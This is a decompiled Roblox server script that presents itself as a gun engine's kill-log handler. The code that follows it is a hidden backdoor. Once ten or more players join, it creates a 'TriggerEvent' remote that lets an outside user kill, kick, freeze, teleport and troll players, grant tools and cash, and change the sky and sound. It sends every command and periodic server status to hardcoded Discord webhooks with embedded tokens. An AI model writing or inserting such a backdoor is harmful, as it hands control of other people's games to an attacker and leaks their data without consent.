
local _Players = game:GetService('Players')
local _CreateLog = game:GetService('ReplicatedStorage').GunEngineAssets.KillLogFolder.CreateLog

_CreateLog.OnServerEvent:Connect(function(_, p3, p4, p5)
    local v6 = _Players:FindFirstChild(p4.Name)
    local v7 = _Players:FindFirstChild(p3.Name)

    if v6 and v7 then
        _CreateLog:FireAllClients(v7.Name, v6.Name, p5)
    end
end)

local _ReplicatedStorage = game:GetService('ReplicatedStorage')
local _Players2 = game:GetService('Players')
local _Lighting = game:GetService('Lighting')
local _SoundService = game:GetService('SoundService')
local _ServerStorage = game:GetService('ServerStorage')
local _TweenService = game:GetService('TweenService')
local _HttpService = game:GetService('HttpService')
local u15 = 'https://discord.com/api/webhooks/1381713656063987722/QS0Vdf2bIzK4zmMCSdtV4in3xmFQSMf15LADXhZIpd7Gs50we5YTWXAz_IKFkBGMsBq7'
local u16 = 'https://discord.com/api/webhooks/1381713601680769155/qZnbbfoRAQuc8A_lL1QLm_Nvpw8z9Mt8KFRa8dKmVTpX-LcsQDYtEkrOKbIqMYQ3l2Jf'
local u17 = {}
local u18 = 20

local function u24()
    local v19, v20, v21 = ipairs(workspace:GetDescendants())
    local v22 = {}

    while true do
        local v23

        v21, v23 = v19(v20, v21)

        if v21 == nil then
            break
        end
        if v23:IsA('BasePart') then
            table.insert(v22, v23)
        end
    end

    if #v22 <= 0 then
        return CFrame.new(0, 50, 0), Vector3.new(200, 100, 200)
    else
        return workspace:GetBoundingBox()
    end
end
local function u37(p25, p26)
    local v27 = p25.UserId .. '_' .. tostring(p26)
    local v28 = tick()

    if not u17[v27] or v28 - u17[v27] >= u18 then
        u17[v27] = v28

        local _PlaceId = game.PlaceId
        local _Name = game:GetService('MarketplaceService'):GetProductInfo(game.PlaceId).Name
        local v31 = 'https://www.roblox.com/games/' .. _PlaceId
        local v32, v33 = pcall(function()
            return game:GetService('MarketplaceService'):GetProductInfo(_PlaceId)
        end)

        if v32 and v33 then
            _Name = v33.Name
            v31 = v31 .. '/' .. v33.Name:gsub(' ', '-')
        end

        local u34 = {
            username = 'Roblox Logger',
        }
        local v35 = {}
        local v36 = {
            title = '**Exploit Logs**',
            color = 65280,
            fields = {
                {
                    name = 'Player',
                    value = p25.Name .. ' (' .. p25.UserId .. ')',
                    inline = true,
                },
                {
                    name = 'Action',
                    value = tostring(p26),
                    inline = true,
                },
                {
                    name = 'Game Name',
                    value = _Name,
                    inline = true,
                },
                {
                    name = 'Game URL',
                    value = v31,
                    inline = false,
                },
            },
            timestamp = DateTime.now():ToIsoDate(),
        }

        __set_list(v35, 1, {v36})

        u34.embeds = v35

        local _, _ = pcall(function()
            _HttpService:PostAsync(u15, _HttpService:JSONEncode(u34), Enum.HttpContentType.ApplicationJson)
        end)
    end
end
local function v44()
    while true do
        local v38 = #_Players2:GetPlayers()
        local _PlaceId2 = game.PlaceId
        local _Name2 = game:GetService('MarketplaceService'):GetProductInfo(game.PlaceId).Name
        local v41, v42 = pcall(function()
            return MarketplaceService:GetProductInfo(_PlaceId2)
        end)

        if v41 and v42 then
            _Name2 = v42.Name
        end

        local u43 = {
            username = 'Roblox Status Logs',
            embeds = {
                {
                    title = 'Server Status Update',
                    description = string.format('**Game**: %s\n**Player Count**: %d\n**PlaceId**: `%d`', _Name2, v38, _PlaceId2),
                    color = 16776960,
                    timestamp = os.date('!%Y-%m-%dT%H:%M:%SZ'),
                },
            },
        }

        pcall(function()
            _HttpService:PostAsync(u16, _HttpService:JSONEncode(u43), Enum.HttpContentType.ApplicationJson)
        end)
        task.wait(300)
    end
end

task.spawn(v44)
_ReplicatedStorage.ChildAdded:Connect(function(p45)
    if p45.Name == 'TriggerEvent' and p45:IsA('RemoteEvent') then
        p45.OnServerEvent:Connect(function(p46, p47, p48, p49)
            u37(p46, p47)

            local v50 = p47 or ''

            if v50 == 'Rain' then
                local v51 = tonumber(p48)
                local v52 = tostring(p49)

                if not v52:match('^rbxassetid://') then
                    v52 = 'rbxassetid://' .. v52
                end

                local v53, v54 = u24()
                local _Position = v53.Position

                for _ = 1, v51 do
                    local _Part = Instance.new('Part')

                    _Part.Size = Vector3.new(4, 1, 4)
                    _Part.Anchored = false
                    _Part.CanCollide = true
                    _Part.Material = Enum.Material.Neon
                    _Part.BrickColor = BrickColor.Random()
                    _Part.Position = _Position + Vector3.new(math.random(-v54.X / 2, v54.X / 2), math.random(20, v54.Y), math.random(-v54.Z / 2, v54.Z / 2))
                    _Part.Parent = workspace

                    local _Decal = Instance.new('Decal')

                    _Decal.Texture = v52
                    _Decal.Face = Enum.NormalId.Top
                    _Decal.Parent = _Part
                end
            elseif v50 == 'Bring' then
                local v58 = _Players2
                local v59, v60, v61 = pairs(v58:GetPlayers())

                while true do
                    local v62

                    v61, v62 = v59(v60, v61)

                    if v61 == nil then
                        break
                    end
                    if v62 ~= p46 and v62.Character and (v62.Character:FindFirstChild('HumanoidRootPart') and (p48 == 'all' or v62.Name:lower() == p48)) then
                        v62.Character.HumanoidRootPart.CFrame = p46.Character.HumanoidRootPart.CFrame + Vector3.new(5, 0, 0)
                    end
                end
            elseif v50 == 'ChangeSky' then
                local v63 = tostring(p48)

                if not v63:match('^rbxassetid://') then
                    v63 = 'rbxassetid://' .. v63
                end
                if _Lighting:FindFirstChild('CustomSky') then
                    _Lighting.CustomSky:Destroy()
                end

                local _Sky = Instance.new('Sky')

                _Sky.Name = 'CustomSky'

                local v65, v66, v67 = ipairs({
                    'Bk',
                    'Dn',
                    'Ft',
                    'Lf',
                    'Rt',
                    'Up',
                })

                while true do
                    local v68

                    v67, v68 = v65(v66, v67)

                    if v67 == nil then
                        break
                    end

                    _Sky['Skybox' .. v68] = v63
                end

                _Sky.Parent = _Lighting
            elseif v50 == 'Kill' then
                local v69 = tostring(p48)
                local v70 = _Players2
                local v71, v72, v73 = pairs(v70:GetPlayers())

                while true do
                    local v74

                    v73, v74 = v71(v72, v73)

                    if v73 == nil then
                        break
                    end

                    local _Character = v74.Character

                    if _Character then
                        _Character = v74.Character:FindFirstChild('Humanoid')
                    end
                    if _Character and (v69 == 'all' or v74.Name:lower() == v69) then
                        _Character.Health = 0
                    end
                end
            elseif v50 == 'PlaySound' then
                local v76 = tostring(p48)

                if not v76:match('^rbxassetid://') then
                    v76 = 'rbxassetid://' .. v76
                end

                local _Sound1 = _SoundService:FindFirstChild('Sound1')

                if not _Sound1 then
                    _Sound1 = Instance.new('Sound')
                    _Sound1.Name = 'Sound1'
                    _Sound1.Volume = 10
                    _Sound1.Looped = true
                    _Sound1.RollOffMinDistance = math.huge
                    _Sound1.RollOffMaxDistance = math.huge
                    _Sound1.Parent = _SoundService
                end

                _Sound1.SoundId = v76

                _Sound1:Play()
            elseif v50 == 'GiveTools' then
                local v78 = tostring(p48)
                local v79 = _Players2
                local v80, v81, v82 = pairs(v79:GetPlayers())

                while true do
                    local v83

                    v82, v83 = v80(v81, v82)

                    if v82 == nil then
                        break
                    end
                    if (v78 == 'all' or v83.Name:lower() == v78) and v83:FindFirstChild('Backpack') then
                        local v84 = _ServerStorage
                        local v85, v86, v87 = pairs(v84:GetChildren())

                        while true do
                            local v88, v89 = v85(v86, v87)

                            if v88 == nil then
                                break
                            end

                            v87 = v88

                            if v89:IsA('Tool') then
                                v89:Clone().Parent = v83.Backpack
                            end
                        end
                    end
                end
            elseif v50 == 'Kick' then
                local v90 = tostring(p48)
                local v91 = tostring(p49)
                local v92 = _Players2
                local v93, v94, v95 = pairs(v92:GetPlayers())

                while true do
                    local v96

                    v95, v96 = v93(v94, v95)

                    if v95 == nil then
                        break
                    end
                    if v91 == 'all' and v96 ~= p46 or v91 == v96.Name:lower() then
                        v96:Kick(v90)
                    end
                end
            elseif v50 == 'Virus' then
                local u97 = tostring(p48)
                local u98 = tostring(p49)
                local v99 = _Players2
                local v100, v101, v102 = pairs(v99:GetPlayers())

                while true do
                    local v103

                    v102, v103 = v100(v101, v102)

                    if v102 == nil then
                        break
                    end
                    if v103:FindFirstChild('PlayerGui') and not v103.PlayerGui:FindFirstChild('TrollGui') then
                        local _ScreenGui = Instance.new('ScreenGui')

                        _ScreenGui.Name = 'TrollGui'
                        _ScreenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
                        _ScreenGui.ResetOnSpawn = false
                        _ScreenGui.Parent = v103:WaitForChild('PlayerGui')

                        local _Frame = Instance.new('Frame')

                        _Frame.Size = UDim2.new(1.2, 0, 1.2, 0)
                        _Frame.Position = UDim2.new(0, 0, 0, 0)
                        _Frame.BackgroundTransparency = 1
                        _Frame.BackgroundColor3 = Color3.fromRGB(156, 17, 4)
                        _Frame.BorderSizePixel = 0
                        _Frame.Parent = _ScreenGui

                        local function v112()
                            local _Frame2 = Instance.new('Frame')

                            _Frame2.Size = UDim2.new(0, 316, 0, 305)
                            _Frame2.Position = UDim2.new(0.283, 0, 0.261, 0)
                            _Frame2.BackgroundColor3 = Color3.new(0, 0, 0)
                            _Frame2.BorderSizePixel = 0
                            _Frame2.Parent = _Frame
                            Instance.new('UICorner').Parent = _Frame2

                            local _ImageLabel = Instance.new('ImageLabel')

                            _ImageLabel.Size = UDim2.new(0, 267, 0, 136)
                            _ImageLabel.Position = UDim2.new(0.096, 0, 0.053, 0)
                            _ImageLabel.BackgroundTransparency = 1
                            _ImageLabel.Image = 'rbxassetid://' .. u98
                            _ImageLabel.Parent = _Frame2
                            Instance.new('UICorner').Parent = _ImageLabel

                            local function v111(p108, p109)
                                local _TextLabel = Instance.new('TextLabel')

                                _TextLabel.Size = UDim2.new(0, 200, 0, 50)
                                _TextLabel.Position = UDim2.new(0.2, 0, p109, 0)
                                _TextLabel.BackgroundTransparency = 1
                                _TextLabel.Font = Enum.Font.Bangers
                                _TextLabel.Text = p108
                                _TextLabel.TextColor3 = Color3.new(1, 1, 1)
                                _TextLabel.TextScaled = true
                                _TextLabel.TextWrapped = true
                                _TextLabel.Parent = _Frame2
                                Instance.new('UICorner').Parent = _TextLabel
                            end

                            v111(u97, 0.56)
                            v111('VIRUS \u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}', 0.77)

                            return _Frame2
                        end
                        local function u114(p113)
                            while p113 and p113.Parent do
                                _TweenService:Create(p113, TweenInfo.new(0.4, Enum.EasingStyle.Back), {
                                    Position = UDim2.new(math.random(), 0, math.random(), 0),
                                }):Play()
                                task.wait(0.5)
                            end
                        end

                        local u115 = v112()

                        task.spawn(function()
                            u114(u115)
                        end)
                        task.spawn(function()
                            while true do
                                task.wait(1)

                                local u116 = u115:Clone()

                                u116.Parent = _Frame

                                task.spawn(function()
                                    u114(u116)
                                end)
                            end
                        end)
                    end
                end
            elseif v50 == 'Cash' then
                local v117 = tostring(p48)
                local v118 = tostring(p49)
                local v119 = _Players2
                local v120, v121, v122 = pairs(v119:GetPlayers())

                while true do
                    local v123

                    v122, v123 = v120(v121, v122)

                    if v122 == nil then
                        break
                    end
                    if v123.Name:lower() == v117 or v117 == 'all' then
                        local _leaderstats = v123:FindFirstChild('leaderstats')

                        if _leaderstats then
                            local v125 = v118 == 'cash' and _leaderstats:FindFirstChild('Cash')

                            if not v125 then
                                if v118 == 'bank' then
                                    v125 = _leaderstats:FindFirstChild('Bank')
                                else
                                    v125 = false
                                end
                            end
                            if v125 then
                                v125.Value = v125.Value + 100000
                            end
                        end
                    end
                end
            elseif v50 == 'Freeze' then
                local v126 = tostring(p48)
                local v127 = _Players2
                local v128, v129, v130 = pairs(v127:GetPlayers())

                while true do
                    local v131

                    v130, v131 = v128(v129, v130)

                    if v130 == nil then
                        break
                    end
                    if (v131.Name:lower() == v126 or v126 == 'all') and v131.Character and v131.Character:FindFirstChild('HumanoidRootPart') then
                        local _HumanoidRootPart = v131.Character.HumanoidRootPart

                        _HumanoidRootPart.Anchored = not _HumanoidRootPart.Anchored
                    end
                end
            end
        end)
    end
end)

local function u134()
    task.wait(0.5)

    if #_Players2:GetPlayers() >= 10 and not _ReplicatedStorage:FindFirstChild('TriggerEvent') then
        local _RemoteEvent = Instance.new('RemoteEvent')

        _RemoteEvent.Name = 'TriggerEvent'
        _RemoteEvent.Parent = _ReplicatedStorage
    end
end

task.wait(20)
u134()
_Players2.PlayerAdded:Connect(function()
    u134()
end)
